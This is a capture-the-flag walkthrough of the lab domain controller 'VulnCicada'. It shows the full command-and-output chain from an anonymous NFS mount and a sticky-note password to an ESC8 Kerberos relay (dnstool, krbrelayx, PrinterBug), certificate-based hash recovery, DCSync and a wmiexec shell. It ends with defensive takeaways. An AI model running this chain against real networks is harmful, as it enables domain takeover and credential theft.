---
title: "VulnCicada"
slug: "vulncicada"
toc:
  - id: "reconnaissance"
    label: "Reconnaissance"
  - id: "smb-enumeration"
    label: "SMB Enumeration"
  - id: "nfs-enumeration"
    label: "NFS Enumeration"
  - id: "looting-the-profiles-share"
    label: "Looting the Profiles Share"
  - id: "domain-and-adcs-enumeration"
    label: "Domain and ADCS Enumeration"
  - id: "privilege-escalation"
    label: "Privilege Escalation"
  - id: "user-flag"
    label: "User Flag"
  - id: "root-flag"
    label: "Root Flag"
  - id: "key-takeaways"
    label: "Key Takeaways"
---

## Reconnaissance

I started with a full-port nmap scan.

```
$ nmap -p- --min-rate=3000 --max-retries=3 -T4 -sCV 10.129.234.48
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-22 20:14 +0000
Nmap scan report for 10.129.234.48
Host is up (0.046s latency).
Not shown: 65511 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
| http-methods:
|_  Potentially risky methods: TRACE
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-22 20:16:04Z)
111/tcp   open  rpcbind       2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/tcp6  rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  2,3,4        111/udp6  rpcbind
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100003  2,3,4       2049/tcp   nfs
|   100003  2,3,4       2049/tcp6  nfs
|   100005  1,2,3       2049/tcp   mountd
|   100005  1,2,3       2049/tcp6  mountd
|   100005  1,2,3       2049/udp   mountd
|   100005  1,2,3       2049/udp6  mountd
|   100021  1,2,3,4     2049/tcp   nlockmgr
|   100021  1,2,3,4     2049/tcp6  nlockmgr
|   100021  1,2,3,4     2049/udp   nlockmgr
|   100021  1,2,3,4     2049/udp6  nlockmgr
|   100024  1           2049/tcp   status
|   100024  1           2049/tcp6  status
|   100024  1           2049/udp   status
|_  100024  1           2049/udp6  status
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2026-11-22T19:53:58
|_Not valid after:  2027-11-22T19:53:58
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2026-11-22T19:53:58
|_Not valid after:  2027-11-22T19:53:58
|_ssl-date: TLS randomness does not represent time
2049/tcp  open  nlockmgr      1-4 (RPC #100021)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2026-11-22T19:53:58
|_Not valid after:  2027-11-22T19:53:58
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2026-11-22T19:53:58
|_Not valid after:  2027-11-22T19:53:58
|_ssl-date: TLS randomness does not represent time
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Not valid before: 2026-11-21T20:01:36
|_Not valid after:  2027-05-23T20:01:36
|_ssl-date: 2026-11-22T20:17:14+00:00; 0s from scanner time.
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
55238/tcp open  msrpc         Microsoft Windows RPC
55486/tcp open  msrpc         Microsoft Windows RPC
64010/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
64011/tcp open  msrpc         Microsoft Windows RPC
64035/tcp open  msrpc         Microsoft Windows RPC
64118/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC-JPQ225; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-11-22T20:16:56
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 200.24 seconds
```

> **Note:** The host is the `cicada.vl` domain controller, and alongside the usual AD ports it runs an RPC portmapper on 111 with NFS behind it on 2049, which is unusual on a Windows DC.

I added the domain and DC hostname to /etc/hosts.

```
$ echo -e '10.129.234.48\t\tcicada.vl dc-jpq225.cicada.vl' | sudo tee -a /etc/hosts
```

I checked what the web server on port 80 was running.

```
$ whatweb http://cicada.vl
http://cicada.vl [200 OK] Country[RESERVED][ZZ], HTTPServer[Microsoft-IIS/10.0], IP[10.129.234.48], Microsoft-IIS[10.0], Title[IIS Windows Server]
```

The web server turned out to be a default IIS install with no real content.

[![The default IIS Windows Server welcome page on port 80](/images/walkthroughs/vulncicada/iis-default-page.png)](/images/walkthroughs/vulncicada/iis-default-page.png)

I fuzzed the web root for directories and the only hits were the AD CS web enrollment endpoints.

```
$ ffuf -w /usr/share/wordlists/dirb/common.txt -u http://cicada.vl/FUZZ -fc 403
<SNIP>
                        [Status: 200, Size: 703, Words: 27, Lines: 32, Duration: 83ms]
certenroll              [Status: 301, Size: 151, Words: 9, Lines: 2, Duration: 96ms]
certsrv                 [Status: 401, Size: 1293, Words: 81, Lines: 30, Duration: 102ms]
:: Progress: [4614/4614] :: Job [1/1] :: 219 req/sec :: Duration: [0:00:14] :: Errors: 0 ::
```

> **Note:** `certsrv` and `certenroll` are the AD CS web enrollment endpoints, and `certsrv` answering with a 401 rather than a 404 means certificate enrollment is live and reachable over plain HTTP. Worth further enumeration once I have valid credentials.

## SMB Enumeration

First I tried to authenticate to SMB as guest.

```
$ nxc smb dc-jpq225.cicada.vl -u 'guest' -p ''
SMB         10.129.234.48   445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.234.48   445    DC-JPQ225        [-] cicada.vl\guest: STATUS_NOT_SUPPORTED
```

Since NTLM was refused, I retried the guest login with Kerberos.

```
$ nxc smb dc-jpq225.cicada.vl -u guest -p '' -k
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        [*]  x64 (name:dc-jpq225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        [-] cicada.vl\guest: KDC_ERR_CLIENT_REVOKED
```

> **Note:** The `NTLM:False` banner means NTLM authentication is disabled on this DC, that is why the first attempt returned `STATUS_NOT_SUPPORTED`. The guest account is also revoked, so SMB is a dead end.

## NFS Enumeration

I listed the NFS exports with showmount. The `/profiles` export is readable by everyone with no authentication required.

```
$ showmount -e dc-jpq225.cicada.vl
Export list for dc-jpq225.cicada.vl:
/profiles (everyone)
```

I mounted the profiles export locally.

```
$ sudo mount -t nfs dc-jpq225.cicada.vl:profiles nfs/
```

The tree showed a home directory per user, two with images inside.

```
$ sudo tree nfs/
nfs/
├── Administrator
│   ├── Documents
│   │   ├── $RECYCLE.BIN
│   │   │   └── desktop.ini
│   │   └── desktop.ini
│   └── vacation.png
├── Daniel.Marshall
├── Debra.Wright
├── Jane.Carter
├── Jordan.Francis
├── Joyce.Andrews
├── Katie.Ward
├── Megan.Simpson
├── Richard.Gibbons
├── Rosie.Powell
│   ├── Documents
│   │   ├── $RECYCLE.BIN
│   │   │   └── desktop.ini
│   │   └── desktop.ini
│   └── marketing.png
└── Shirley.West

16 directories, 6 files
```

## Looting the Profiles Share

I opened the marketing.png from Rosie Powell's profile to see what it was.

```
$ sudo open nfs/Rosie.Powell/marketing.png
```

The photo showed a workstation with a sticky note reading `Cicada123` stuck to the desk.

[![The marketing.png photo from Rosie Powell's profile with a sticky note reading Cicada123](/images/walkthroughs/vulncicada/marketing-sticky-note.png)](/images/walkthroughs/vulncicada/marketing-sticky-note.png)

> **Note:** The image lives in Rosie's own home directory, so the first guess is that this is Rosie's password, and the directory name must be the username.

I tested the password from the note against rosie.powell account.

```
$ nxc smb dc-jpq225.cicada.vl -u rosie.powell -p Cicada123 -k
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        [*]  x64 (name:dc-jpq225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        [+] cicada.vl\rosie.powell:Cicada123
```

The credentials `rosie.powell:Cicada123` are valid, which gives me an authenticated domain foothold.

## Domain and ADCS Enumeration

I ran the BloodHound collector with Rosie's credentials to map the domain.

```
$ bloodhound-ce-python -u rosie.powell -p Cicada123 -d cicada.vl --auth-method kerberos -ns 10.129.234.48 --zip -c all
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: cicada.vl
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc-jpq225.cicada.vl
<SNIP>
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Found 14 users
INFO: Found 54 groups
INFO: Found 2 gpos
INFO: Found 2 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC-JPQ225.cicada.vl
INFO: Done in 00M 11S
INFO: Compressing output into 20261122212833_bloodhound.zip
```

BloodHound showed no useful ACL path for rosie.powell, so I pivoted to certificate services instead.

I enumerated the shares and spotted the CertEnroll share tied to AD CS.

```
$ nxc smb dc-jpq225.cicada.vl -u rosie.powell -p Cicada123 -k --shares
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        [*]  x64 (name:dc-jpq225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        [+] cicada.vl\rosie.powell:Cicada123
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        [*] Enumerated shares
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        Share           Permissions     Remark
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        -----           -----------     ------
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        ADMIN$                          Remote Admin
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        C$                              Default share
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        CertEnroll      READ            Active Directory Certificate Services share
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        IPC$            READ            Remote IPC
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        NETLOGON        READ            Logon server share
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        profiles$       READ,WRITE
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        SYSVOL          READ            Logon server share
```

I ran Certipy to enumerate the certificate templates and the CA configuration.

```
$ certipy-ad find -stdout -u 'rosie.powell@cicada.vl' -p Cicada123 -k -dc-host dc-jpq225.cicada.vl
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] KRB5CCNAME environment variable not set
[!] Target name (-target) not specified and Kerberos authentication is used. This might fail
[!] DNS resolution failed: The DNS query name does not exist: dc-jpq225.cicada.vl.
[!] Use -debug to print a stacktrace
[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 13 issuance policies
[*] Found 0 OIDs linked to templates
[!] DNS resolution failed: The DNS query name does not exist: DC-JPQ225.cicada.vl.
[!] Use -debug to print a stacktrace
[*] Retrieving CA configuration for 'cicada-DC-JPQ225-CA' via RRP
[*] Successfully retrieved CA configuration for 'cicada-DC-JPQ225-CA'
[*] Checking web enrollment for CA 'cicada-DC-JPQ225-CA' @ 'DC-JPQ225.cicada.vl'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : cicada-DC-JPQ225-CA
    DNS Name                            : DC-JPQ225.cicada.vl
    Certificate Subject                 : CN=cicada-DC-JPQ225-CA, DC=cicada, DC=vl
    Certificate Serial Number           : 6372AC75D22E82B94C328AD12A9E81CF
    Certificate Validity Start          : 2026-11-22 19:57:39+00:00
    Certificate Validity End            : 2526-11-22 20:07:39+00:00
    Web Enrollment
      HTTP
        Enabled                         : True
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : CICADA.VL\Administrators
      Access Rights
        ManageCa                        : CICADA.VL\Administrators
                                          CICADA.VL\Domain Admins
                                          CICADA.VL\Enterprise Admins
        ManageCertificates              : CICADA.VL\Administrators
                                          CICADA.VL\Domain Admins
                                          CICADA.VL\Enterprise Admins
        Enroll                          : CICADA.VL\Authenticated Users
    [!] Vulnerabilities
      ESC8                              : Web Enrollment is enabled over HTTP.
Certificate Templates
<SNIP>
```

> **Note:** ESC8 is the AD CS web enrollment relay. The CA accepts certificate requests over plain HTTP, so any account authentication I can coerce and relay to `certsrv` comes back as a valid certificate. The usual way to abuse this is an NTLM relay, but NTLM is disabled on this DC, so I have to relay Kerberos instead and target the DC's own machine account.

## Privilege Escalation

Kerberos relaying needs the coerced authentication to arrive at a name I control while still carrying a service ticket the CA will accept. The trick is to add a DNS record whose name is a marshalled target that points back to my host, so I added it over LDAP with Rosie's credentials. The Hacker Recipes has a thorough write-up of [the Kerberos relay technique](https://www.thehacker.recipes/ad/movement/kerberos/relay) if you want the full mechanics.

```
$ python3 dnstool.py -u cicada.vl\\rosie.powell -p Cicada123 -k -dns-ip 10.129.234.48 --tcp -dc-ip 10.129.234.48 -a add -d 10.10.14.56 -r dc-jpq2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA dc-jpq225.cicada.vl --zone cicada.vl
[-] Connecting to host...
[-] Binding to host
[+] Bind OK
[-] Adding new record
[+] LDAP operation completed successfully
```

I started krbrelayx in Kerberos relay mode, set to request a DomainController certificate from the CA's web enrollment.

```
$ python3 krbrelayx.py -t http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp --adcs --template DomainController -v dc-jpq225.cicada.vl
[*] Protocol Client LDAPS loaded..
[*] Protocol Client LDAP loaded..
[*] Protocol Client SMB loaded..
[*] Protocol Client HTTPS loaded..
[*] Protocol Client HTTP loaded..
[*] Running in attack mode to single host
[*] Running in kerberos relay mode because no credentials were specified.
[*] Setting up SMB Server
[*] Setting up HTTP Server on port 80

[*] Setting up DNS Server
[*] Servers started, waiting for connections
```

With the relay listening, I coerced the domain controller into authenticating to my marshalled host name using the printer bug.

```
$ python3 printerbug.py 'cicada.vl/rosie.powell:Cicada123'@dc-jpq225.cicada.vl -k dc-jpq2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA
[*] Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Attempting to trigger authentication via rprn RPC at dc-jpq225.cicada.vl
[-] CCache file is not found. Skipping...
[*] Bind OK
[*] Got handle
DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
[*] Triggered RPC backconnect, this may or may not have worked
```

The `rpc_s_access_denied` at the end is expected, since the coercion still fires the callback before the RPC call is refused. Back in the krbrelayx window the relayed authentication came through and a certificate was issued for the DC machine account.

```
[*] SMBD: Received connection from 10.129.234.48
[*] HTTP server returned status code 200, treating as a successful login
[*] SMBD: Received connection from 10.129.234.48
[-] Unsupported MechType 'NTLMSSP - Microsoft NTLM Security Support Provider'
[*] SMBD: Received connection from 10.129.234.48
[-] Unsupported MechType 'NTLMSSP - Microsoft NTLM Security Support Provider'
[*] Using template name: DomainController
[*] Generating CSR...
[*] CSR generated!
[*] Getting certificate...
[*] GOT CERTIFICATE! ID 88
[*] Writing PKCS#12 certificate to ./dc-jpq225.cicada.vl.pfx
[*] Certificate successfully written to file
```

I used the machine certificate to request a TGT and recover the DC account's NT hash.

```
$ certipy-ad auth -pfx dc-jpq225.cicada.vl.pfx -domain cicada.vl -dc-ip 10.129.234.48
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC-JPQ225.cicada.vl'
[*]     Security Extension SID: 'S-1-5-21-687703393-1447795882-66098247-1000'
[*] Using principal: 'dc-jpq225$@cicada.vl'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc-jpq225.ccache'
[*] Wrote credential cache to 'dc-jpq225.ccache'
[*] Trying to retrieve NT hash for 'dc-jpq225$'
[*] Got hash for 'dc-jpq225$@cicada.vl': aad3b435b51404eeaad3b435b51404ee:a65952c664e9cf5de60195626edbeee3
```

With the domain controller's hash I performed a DCSync for the Administrator account.

```
$ impacket-secretsdump cicada.vl/dc-jpq225\$@dc-jpq225.cicada.vl -k -hashes :a65952c664e9cf5de60195626edbeee3 -just-dc-user administrator
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
[-] CCache file is not found. Skipping...
Administrator:500:aad3b435b51404eeaad3b435b51404ee:85a0da53871a9d56b6cd05deda3a5e87:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:f9181ec2240a0d172816f3b5a185b6e3e0ba773eae2c93a581d9415347153e1a
Administrator:aes128-cts-hmac-sha1-96:926e5da4d5cd0be6e1cea21769bb35a4
Administrator:des-cbc-md5:fd2a29621f3e7604
[*] Cleaning up...
```

## User Flag

I used the Administrator hash with wmiexec to get a shell on the DC and read the user flag.

```
$ impacket-wmiexec cicada.vl/administrator@dc-jpq225.cicada.vl -k -hashes :85a0da53871a9d56b6cd05deda3a5e87
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] SMBv3.0 dialect used
[-] CCache file is not found. Skipping...
[-] CCache file is not found. Skipping...
[-] CCache file is not found. Skipping...
[-] CCache file is not found. Skipping...
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>type c:\users\Administrator\desktop\user.txt
060a************************f5f9
```

## Root Flag

The root flag was in the same Administrator desktop, so I read it from the same shell.

```
C:\>type c:\users\Administrator\desktop\root.txt
aa81************************62b2
```

## Key Takeaways

**NFS exported the entire user profile tree to everyone** — the `/profiles` export was mountable with no authentication, which handed me a per-user directory listing and the files inside before I had a single credential. Home directories should never be shared over NFS with an `everyone` access rule. Export them to authenticated hosts only, with root squashing and per-user permissions, so an anonymous mount cannot read another user's files.

**Credentials in an image** — the foothold came from `Cicada123` written on a sticky note in an image, which no file-content scanner would flag as a secret. Credentials belong in a password manager, never in documents, images, or screenshots that end up on a share. User awareness training has to cover the sticky-note-on-the-monitor habit as much as reused passwords.

**Disabling NTLM did not stop the relay** — the DC required Kerberos authentication, which defeats the classic NTLM relay, but ESC8 was still exploitable through Kerberos relaying against the CA's HTTP enrollment. Turning off NTLM is good hygiene but it is not a substitute for fixing the relay target. Remove HTTP web enrollment, require HTTPS, and enable Extended Protection for Authentication on the CA so a relayed ticket is bound to the channel it arrived on.

**A certificate for the DC's machine account meant full domain compromise** — coercing the DC and relaying its authentication to AD CS produced a certificate for the machine account, whose replication rights made DCSync and the Administrator hash trivial. Keep the CA role off domain controllers, restrict who can coerce authentication by patching and disabling the print spooler where it is not needed, and monitor for certificate requests using the DomainController template from unexpected sources.
